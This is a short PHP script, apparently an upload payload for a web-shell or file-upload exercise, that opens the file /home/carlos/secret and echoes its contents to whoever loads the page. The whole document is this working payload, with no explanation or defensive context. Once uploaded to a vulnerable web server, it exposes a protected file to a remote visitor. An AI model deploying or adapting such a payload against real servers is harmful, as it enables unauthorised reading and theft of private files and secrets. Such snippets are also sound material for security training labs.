<?php $file=fopen("/home/carlos/secret","r"); 
$content = fread($file, filesize("/home/carlos/secret")); 
echo $content; 
?>
